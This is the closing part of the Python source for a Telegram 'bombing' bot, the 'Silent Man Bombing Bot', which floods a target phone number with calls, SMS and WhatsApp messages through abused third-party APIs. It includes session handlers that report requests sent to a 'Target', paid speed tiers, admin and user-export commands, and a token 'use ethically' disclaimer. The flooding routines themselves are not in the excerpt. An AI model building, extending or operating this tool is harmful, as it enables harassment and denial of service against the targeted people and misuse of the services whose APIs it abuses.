            [InlineKeyboardButton("📞 CONTACT ADMIN", url=f"https://t.me/{BOT_DEVELOPER.replace('@', '')}")],
            [InlineKeyboardButton("📢 JOIN CHANNEL", url=f"https://t.me/{FORCE_JOIN_CHANNEL.replace('@', '')}")],
            [InlineKeyboardButton("⬅️ BACK TO MENU", callback_data="back_to_menu")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(premium_text, reply_markup=reply_markup, parse_mode=ParseMode.HTML)
    
    elif data == "my_account":
        mock_update = type('MockUpdate', (), {
            'effective_user': query.from_user,
            'effective_chat': type('MockChat', (), {'id': chat_id})(),
            'callback_query': query,
            'message': query.message
        })()
        
        await myaccount_command(mock_update, context)
    
    elif data == "help_menu":
        mock_update = type('MockUpdate', (), {
            'effective_user': query.from_user,
            'effective_chat': type('MockChat', (), {'id': chat_id})(),
            'callback_query': query,
            'message': query.message
        })()
        
        await help_command(mock_update, context)
    
    elif data == "verify_join":
        await query.answer("Please send /start after joining the channel", show_alert=True)
    
    elif data == "back_to_menu":
        mock_update = type('MockUpdate', (), {
            'effective_user': query.from_user,
            'effective_chat': type('MockChat', (), {'id': chat_id})(),
            'message': query.message
        })()
        
        await start_command(mock_update, context)
    
    # Export feature callbacks
    elif data == "export_csv":
        await export_users_csv(update, context)
        await query.message.delete()
    elif data == "export_json":
        await export_users_json(update, context)
        await query.message.delete()
    elif data == "export_zip":
        await export_all_zip(update, context)
        await query.message.delete()
    elif data == "export_cancel":
        await query.edit_message_text("❌ Export cancelled.")
    
    elif data.startswith("stop_"):
        session_id = int(data.replace("stop_", ""))
        if session_id in active_sessions:
            active_sessions[session_id]['active'] = False
            
            session = active_sessions[session_id]
            stop_msg = f"""
⏹️ MISSION ABORTED

📱 Target: {session.get('target', 'Unknown')}
📊 Total Requests: {session.get('requests_sent', 0):,}

📞 Call: {session.get('call_requests', 0):,} reqs (✅ {session.get('call_success', 0)})
📱 SMS: {session.get('sms_requests', 0):,} reqs (✅ {session.get('sms_success', 0)})
💬 WhatsApp: {session.get('whatsapp_requests', 0):,} reqs (✅ {session.get('whatsapp_success', 0)})

⚠️ RESPONSIBLE USAGE: Use ethically. Don't bomb emergency numbers.

Session terminated by user request.

👨‍💻 Developer: {BOT_DEVELOPER}
"""
            
            keyboard = [
                [InlineKeyboardButton("💣 LAUNCH NEW BOMBING", callback_data="start_bombing")]
            ]
            reply_markup = InlineKeyboardMarkup(keyboard)
            
            try:
                await query.edit_message_text(
                    stop_msg,
                    reply_markup=reply_markup,
                    parse_mode=ParseMode.HTML
                )
            except:
                await context.bot.send_message(
                    chat_id=chat_id, 
                    text=stop_msg, 
                    reply_markup=reply_markup, 
                    parse_mode=ParseMode.HTML
                )
            
            if chat_id in bombing_messages:
                del bombing_messages[chat_id]
        else:
            await context.bot.send_message(chat_id=chat_id, text="Session not found or already stopped!")

# ==================== MAIN FUNCTION ====================
def main():
    global start_time
    start_time = time.time()
    
    # Start health check server
    start_health_check_server()
    
    # Create application
    application = Application.builder().token(BOT_TOKEN).build()
    
    # Add command handlers
    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CommandHandler("bomb", bomb_command))
    application.add_handler(CommandHandler("stop", stop_command))
    application.add_handler(CommandHandler("status", status_command))
    application.add_handler(CommandHandler("myaccount", myaccount_command))
    application.add_handler(CommandHandler("help", help_command))
    
    # Admin commands
    application.add_handler(CommandHandler("admin", admin_command))
    application.add_handler(CommandHandler("users", users_command))
    application.add_handler(CommandHandler("ban", ban_command))
    application.add_handler(CommandHandler("unban", unban_command))
    application.add_handler(CommandHandler("upgrade", upgrade_command))
    application.add_handler(CommandHandler("downgrade", downgrade_command))
    application.add_handler(CommandHandler("protect", protect_command))
    application.add_handler(CommandHandler("broadcast", broadcast_command))
    application.add_handler(CommandHandler("logs", logs_command))
    
    # Export commands (admin only)
    application.add_handler(CommandHandler("export", export_command))
    application.add_handler(CommandHandler("export_users", export_users_command))
    application.add_handler(CommandHandler("export_json", export_json_command))
    
    # Hidden admin commands for API management
    application.add_handler(CommandHandler("apistats", apistats_command))
    application.add_handler(CommandHandler("reloadapis", reloadapis_command))
    
    # Message handler
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    
    # Callback handler
    application.add_handler(CallbackQueryHandler(callback_handler))
    
    # Load APIs automatically on startup
    asyncio.get_event_loop().run_until_complete(load_apis_from_file())
    
    # Set admins
    for admin_id in ADMIN_IDS:
        db.set_admin(admin_id, 1)
    
    # Count APIs
    call_count = sum(len(apis['call'].get(cc, [])) for cc in apis['call'])
    sms_count = sum(len(apis['sms'].get(cc, [])) for cc in apis['sms'])
    whatsapp_count = sum(len(apis['whatsapp'].get(cc, [])) for cc in apis['whatsapp'])
    
    print("=" * 60)
    print("🚀 SILENT MAN BOMBING BOT V8.0.0")
    print("=" * 60)
    print(f"✅ Bot Token: Configured")
    print(f"👑 Admins: {ADMIN_IDS}")
    print(f"📢 Force Join: {FORCE_JOIN_CHANNEL}")
    print(f"📊 APIs Auto-Loaded:")
    print(f"   • 📞 Call APIs: {call_count}")
    print(f"   • 📱 SMS APIs: {sms_count}")
    print(f"   • 💬 WhatsApp APIs: {whatsapp_count}")
    print(f"📋 Session Limits:")
    print(f"   • Users: {USER_MAX_SESSIONS} session")
    print(f"   • Admins: {ADMIN_MAX_SESSIONS} sessions")
    print(f"⚡ Speed Configuration:")
    print(f"   • Free: {FREE_SPEED} reqs/sec")
    print(f"   • Premium: MAX {PREMIUM_MAX_SPEED} reqs/sec")
    print(f"   • Ultra: MAX {ULTRA_MAX_SPEED} reqs/sec")
    print(f"🎯 Priority Distribution:")
    print(f"   • 📞 CALL: {CALL_PRIORITY}%")
    print(f"   • 📱 SMS: {SMS_PRIORITY}%")
    print(f"   • 💬 WHATSAPP: {WHATSAPP_PRIORITY}%")
    print(f"📤 Export Feature: Enabled (CSV/JSON/ZIP)")
    print(f"👨‍💻 Developer: {BOT_DEVELOPER}")
    print("=" * 60)
    print("🚀 Bot is starting...")
    print("✅ Bot is ready!")
    
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == '__main__':
    main()